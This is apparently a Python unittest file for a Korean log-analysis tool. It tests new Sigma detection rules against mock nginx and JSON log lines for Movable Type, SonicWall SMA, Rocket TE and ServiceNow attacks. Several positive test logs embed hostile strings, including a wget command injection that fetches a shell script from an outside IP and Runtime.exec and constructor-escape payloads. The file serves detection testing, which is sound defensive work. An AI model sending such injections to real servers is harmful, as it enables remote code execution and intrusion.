"""2026-12-29 HawkEye 매일 보안 업그레이드 — 신규 Sigma 룰 회귀 테스트.

표준 라이브러리 unittest 만 사용한다. 모든 공격 로그는 문자열로 만든
**모의 로그**이며 실제 서버·외부 서비스에 어떤 요청도 보내지 않는다.

실행:
    cd hawkeye
    python3 -m unittest discover -s tests -v
"""

from __future__ import annotations

import sys
import unittest
from pathlib import Path

PROJECT_ROOT = Path(__file__).resolve().parents[1]
if str(PROJECT_ROOT) not in sys.path:
    sys.path.insert(0, str(PROJECT_ROOT))

from hawkeye import analyze_file, analyze_text  # noqa: E402
from hawkeye.rules import load_default_rules  # noqa: E402

RULES_DIR = PROJECT_ROOT / "rules" / "sigma"
SAMPLES = PROJECT_ROOT / "samples"

NEW_RULE_FILES = {
    "sigma_movable_type_exploit.yml": "Movable Type 원격 코드·명령 주입 시도",
    "sigma_sonicwall_sma_rest_bypass.yml": "SonicWall SMA 1000 관리 콘솔 REST API 인증 우회 시도",
    "sigma_rte_websocket_relay.yml": "Rocket TE Web Edition 비인증 WebSocket TCP 릴레이 시도",
    "sigma_servicenow_unsafe_reflection.yml": "ServiceNow AI Platform unsafe reflection 샌드박스 우회 시도",
    "sigma_exposed_diag_endpoints.yml": "진단·개발용 API 경로 외부 노출",
}

# 각 룰을 발동시켜야 하는 모의 공격 로그 (nginx 한 줄 / JSONL 한 줄)
POSITIVE_LOGS = {
    "sigma_movable_type_exploit.yml": [
        '203.0.113.60 - - [29/Dec/2026:09:10:00 +0900] "GET /cgi-bin/mt/mt-wizard.cgi?step=4&cmd=;wget%20http://198.51.100.9/x.sh HTTP/1.1" 200 512 "-" "curl/8.4.0"',
        '{"timestamp":"2026-12-29T09:11:00+09:00","event":"http_request","src_ip":"203.0.113.61",'
        '"path":"/mt/mt.cgi","method":"POST","status":200,'
        '"message":"POST /mt/mt.cgi?__mode=run payload=system(\'id\')"}',
    ],
    "sigma_sonicwall_sma_rest_bypass.yml": [
        '203.0.113.70 - - [29/Dec/2026:10:00:00 +0900] "POST /api/sma/1.0/config/access-rule HTTP/1.1" 200 128 "-" "curl/8.4.0"',
        '{"timestamp":"2026-12-29T10:01:00+09:00","event":"http_request","src_ip":"203.0.113.71",'
        '"path":"/api/v1/sma/users","method":"GET","status":200}',
    ],
    "sigma_rte_websocket_relay.yml": [
        '203.0.113.80 - - [29/Dec/2026:11:00:00 +0900] "GET /rte/ws?host=10.20.0.5&port=22 HTTP/1.1" 101 0 "-" "Mozilla/5.0"',
        '{"timestamp":"2026-12-29T11:01:00+09:00","event":"http_request","src_ip":"203.0.113.81",'
        '"path":"/websocket/terminal","method":"GET","status":101,'
        '"message":"GET /websocket/terminal HTTP/1.1 Upgrade: websocket"}',
    ],
    "sigma_servicenow_unsafe_reflection.yml": [
        '203.0.113.90 - - [29/Dec/2026:12:00:00 +0900] "POST /api/now/table/sys_script HTTP/1.1" 200 512 "-" "curl/8.4.0" body=java.lang.Runtime.getRuntime().exec("id")',
        '{"timestamp":"2026-12-29T12:01:00+09:00","event":"http_request","src_ip":"203.0.113.91",'
        '"path":"/sys_ui_script.do","method":"POST","status":200,'
        '"message":"servicenow script: this.constructor.constructor(\'return process\')()"}',
    ],
    "sigma_exposed_diag_endpoints.yml": [
        '203.0.113.95 - - [29/Dec/2026:13:00:00 +0900] "GET /actuator/env HTTP/1.1" 200 512 "-" "curl/8.4.0"',
        '203.0.113.96 - - [29/Dec/2026:13:01:00 +0900] "GET /swagger-ui/index.html HTTP/1.1" 200 2048 "-" "Mozilla/5.0"',
    ],
}

# 정상·점검 목적이거나 막힌(404·403) 요청 — 새 룰이 오탐을 내면 안 된다.
NEGATIVE_LOGS = [
    # Movable Type 정상 관리 화면 조회
    '203.0.113.62 - - [29/Dec/2026:09:12:00 +0900] "GET /mt/mt.cgi?__mode=view&blog_id=1 HTTP/1.1" 200 512 "-" "Mozilla/5.0"',
    # SMA 헬스 체크만 하는 정상 호출
    '203.0.113.72 - - [29/Dec/2026:10:02:00 +0900] "GET /api/sma/1.0/health HTTP/1.1" 200 64 "-" "curl/8.4.0"',
    # 일반 WebSocket 헬스 체크 · Web Edition 첫 화면
    '203.0.113.82 - - [29/Dec/2026:11:02:00 +0900] "GET /websocket/health HTTP/1.1" 200 32 "-" "Mozilla/5.0"',
    '203.0.113.83 - - [29/Dec/2026:11:03:00 +0900] "GET /rte/ HTTP/1.1" 200 2048 "-" "Mozilla/5.0"',
    # ServiceNow 일반 테이블 조회
    '203.0.113.92 - - [29/Dec/2026:12:02:00 +0900] "GET /api/now/table/incident?sysparm_limit=10 HTTP/1.1" 200 2048 "-" "Mozilla/5.0"',
    # 404·403 으로 막힌 진단 경로 열거는 기존 열거 탐지에 맡긴다
    '203.0.113.93 - - [29/Dec/2026:13:02:00 +0900] "GET /actuator/env HTTP/1.1" 404 162 "-" "curl/8.4.0"',
    '203.0.113.94 - - [29/Dec/2026:13:03:00 +0900] "GET /swagger-ui.html HTTP/1.1" 403 199 "-" "curl/8.4.0"',
]


def sigma_alerts(analysis) -> list:
    return [alert for alert in analysis.alerts if alert.rule_type == "Sigma"]


class NewSigmaRuleFilesTest(unittest.TestCase):
    """새 룰 파일이 모두 로드되고 설명·출처가 들어 있는지 확인한다."""

    @classmethod
    def setUpClass(cls) -> None:
        cls.engine = load_default_rules()

    def test_all_new_rule_files_load_without_issues(self) -> None:
        self.assertEqual(self.engine.issues, [])
        self.assertEqual(self.engine.summary()["sigma"], 17)
        self.assertEqual(self.engine.summary()["yara"], 4)
        self.assertEqual(self.engine.summary()["total"], 21)
        names = [rule.name for rule in self.engine]
        for filename, prefix in NEW_RULE_FILES.items():
            path = RULES_DIR / filename
            self.assertTrue(path.is_file(), filename)
            self.assertTrue(
                any(name.startswith(prefix) for name in names),
                f"{filename} 룰이 엔진에 올라오지 않았습니다",
            )

    def test_new_rules_have_korean_description_and_references(self) -> None:
        rules_by_name = {rule.name: rule for rule in self.engine}
        for filename, prefix in NEW_RULE_FILES.items():
            rule = next(rule for name, rule in rules_by_name.items() if name.startswith(prefix))
            text = (RULES_DIR / filename).read_text(encoding="utf-8")
            self.assertTrue(rule.description.strip(), filename)
            self.assertIn("습니다", rule.description, filename)  # 한국어 설명
            self.assertIn("https://", text, filename)            # 출처 URL 주석
            self.assertEqual(rule.kind, "Sigma", filename)
            self.assertIn("level", text, filename)
            self.assertTrue(rule.references, filename)

    def test_cve_and_kisa_evidence_is_cited(self) -> None:
        evidence = {
            "sigma_movable_type_exploit.yml": ("CVE-2026-125615", "CVE-2026-139968", "cisa.gov"),
            "sigma_sonicwall_sma_rest_bypass.yml": ("CVE-2026-152654", "cveguru.com"),
            "sigma_rte_websocket_relay.yml": ("CVE-2026-155261", "cveguru.com"),
            "sigma_servicenow_unsafe_reflection.yml": ("CVE-2026-138442", "nvd.nist.gov"),
            "sigma_exposed_diag_endpoints.yml": ("KISA", "krcert.or.kr", "/actuator", "/swagger"),
        }
        for filename, needles in evidence.items():
            text = (RULES_DIR / filename).read_text(encoding="utf-8")
            for needle in needles:
                self.assertIn(needle, text, f"{filename} 에 {needle} 근거가 없습니다")


class NewSigmaRuleDetectionTest(unittest.TestCase):
    """신규 Sigma 룰 4종 + 진단 경로 노출 룰의 탐지/비탐지."""

    @classmethod
    def setUpClass(cls) -> None:
        cls.engine = load_default_rules()

    def _labels(self, text: str) -> set[str]:
        analysis = analyze_text(text, rules=self.engine)
        return {alert.label for alert in sigma_alerts(analysis)}

    def test_positive_mock_logs_fire_each_rule(self) -> None:
        for filename, logs in POSITIVE_LOGS.items():
            prefix = NEW_RULE_FILES[filename]
            for index, log in enumerate(logs):
                with self.subTest(rule=filename, case=index):
                    labels = self._labels(log)
                    self.assertTrue(
                        any(label.startswith(prefix) for label in labels),
                        f"{filename} 룰이 발동하지 않았습니다: {labels}",
                    )

    def test_benign_and_blocked_logs_do_not_fire_new_rules(self) -> None:
        prefixes = tuple(NEW_RULE_FILES.values())
        for log in NEGATIVE_LOGS:
            with self.subTest(log=log[:60]):
                labels = self._labels(log)
                fired = [label for label in labels if label.startswith(prefixes)]
                self.assertEqual(fired, [], f"오탐: {fired}")

    def test_alert_severity_is_danger_or_caution_as_designed(self) -> None:
        expected = {
            "sigma_movable_type_exploit.yml": ("위험", 85),
            "sigma_sonicwall_sma_rest_bypass.yml": ("위험", 85),
            "sigma_rte_websocket_relay.yml": ("위험", 75),
            "sigma_servicenow_unsafe_reflection.yml": ("위험", 85),
            "sigma_exposed_diag_endpoints.yml": ("주의", 50),
        }
        for filename, (severity, score) in expected.items():
            prefix = NEW_RULE_FILES[filename]
            analysis = analyze_text(POSITIVE_LOGS[filename][0], rules=self.engine)
            alert = next(a for a in sigma_alerts(analysis) if a.label.startswith(prefix))
            with self.subTest(rule=filename):
                self.assertEqual(alert.severity, severity)
                self.assertEqual(alert.score, score)
                self.assertTrue(alert.reason.strip())
                self.assertNotIn("\n", alert.reason)
                self.assertTrue(alert.evidence)
                self.assertIn("일치했습니다", alert.reason)

    def test_diagnostic_rule_does_not_trip_on_404_enumeration_sample(self) -> None:
        # 기본 룰을 켠 웹 대시보드(--serve)는 이 샘플에 기존 Sigma 룰을 함께 적용하므로,
        # 새 진단 경로 룰이 404 열거 요청에 추가로 발동하지 않는지만 확인한다.
        analysis = analyze_file(SAMPLES / "suspicious_enum.log", rules=self.engine)
        labels = {alert.label for alert in analysis.alerts if alert.rule_type == "Sigma"}
        self.assertFalse(any(label.startswith("진단·개발용 API 경로 외부 노출") for label in labels))
        # 기본 룰 없이 보는 기존 CLI 기본 판정(주의, 65점)은 그대로다.
        plain = analyze_file(SAMPLES / "suspicious_enum.log")
        self.assertEqual(plain.score, 65)
        self.assertEqual(plain.verdict, "주의")


class NewSigmaRuleNoFalsePositiveTest(unittest.TestCase):
    """기존 정상 샘플·공격 샘플에서 새 룰이 오탐을 내지 않는지 확인한다."""

    @classmethod
    def setUpClass(cls) -> None:
        cls.engine = load_default_rules()
        cls.new_prefixes = tuple(NEW_RULE_FILES.values())

    def test_normal_log_stays_safe(self) -> None:
        analysis = analyze_file(SAMPLES / "normal.log", rules=self.engine)
        self.assertEqual(analysis.alerts, [])
        self.assertEqual(analysis.score, 0)
        self.assertEqual(analysis.verdict, "안전")

    def test_attack_spray_has_no_signature_alerts(self) -> None:
        analysis = analyze_file(SAMPLES / "attack_spray.log", rules=self.engine)
        self.assertTrue(all(alert.rule_type == "" for alert in analysis.alerts))

    def test_existing_attack_samples_do_not_trip_new_rules(self) -> None:
        for name in ("mixed_artex.log", "suspicious_enum.log", "attack_spray.log", "normal.log"):
            analysis = analyze_file(SAMPLES / name, rules=self.engine)
            fired = [
                alert.label for alert in sigma_alerts(analysis)
                if alert.label.startswith(self.new_prefixes)
            ]
            with self.subTest(sample=name):
                self.assertEqual(fired, [], f"{name}: {fired}")


if __name__ == "__main__":
    unittest.main(verbosity=2)
